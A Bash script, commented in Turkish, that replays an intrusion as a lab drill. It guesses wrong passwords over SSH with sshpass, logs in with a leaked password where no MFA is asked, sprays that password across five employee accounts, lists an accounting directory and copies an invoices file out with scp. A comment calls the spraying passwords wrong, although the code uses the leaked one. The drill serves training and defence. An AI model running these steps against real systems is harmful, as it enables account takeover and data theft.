#!/bin/bash
# Tatbikat: saldırıyı yeniden oynatır. Yalnızca bu lab'daki sunucuya, sabit birkaç parolayla bağlanır.
#
#   saldiri.sh kart     olay kartındaki iz: önce yanlış parolalar, sonra doğrusu
#   saldiri.sh gercek   2021'de bilinen hâli: sızmış parola ilk denemede doğru
#   saldiri.sh yayilma  içeri girdikten sonra aynı adresten çalışan hesaplarını birer kez dener
set -u
HEDEF=eski-vpn@uzak-erisim
SIZAN=Boru-Hatti-1962

dene() { SSHPASS="$1" sshpass -e ssh "$HEDEF" "${2:-true}"; }
adim() { printf '\n[%s] %s\n' "$(date +%T)" "$1"; }

case "${1:-}" in
    kart)
        adim "Adım 1: eski hesaba yanlış parolalar"
        for yanlis in Boru-Hatti-2019 Boru-Hatti-2020 Boru-Hatti-2021 Boru-1962 Hatti-1962 boru-hatti; do
            dene "$yanlis"
        done ;;
    gercek | yayilma) ;;
    *) echo "kullanım: saldiri.sh kart | gercek | yayilma"; exit 2 ;;
esac

adim "Adım 2: sızmış parolayla giriş (MFA sorulmuyor)"
dene "$SIZAN" 'echo "içerideyim: $(whoami)@$(hostname)"' || exit 1

if [ "$1" = yayilma ]; then
    adim "Adım 3: aynı adresten beş çalışan hesabına birer yanlış parola"
    for kisi in ayse mehmet zeynep burak elif; do
        SSHPASS=Boru-Hatti-1962 sshpass -e ssh "$kisi@uzak-erisim" true
    done
    exit 0
fi

adim "Adım 3: içeride ne var?"
dene "$SIZAN" 'ls -l /srv/muhasebe'

adim "Adım 4: örnek dosya lab içindeki saldırgan makinesine kopyalanıyor"
SSHPASS="$SIZAN" sshpass -e scp "$HEDEF:/srv/muhasebe/faturalar.csv" /tmp/ && ls -l /tmp/faturalar.csv

adim "Adım 5: fidye yazılımı. Yalnızca raporda anlatılır, burada çalıştırılan bir şey yok."
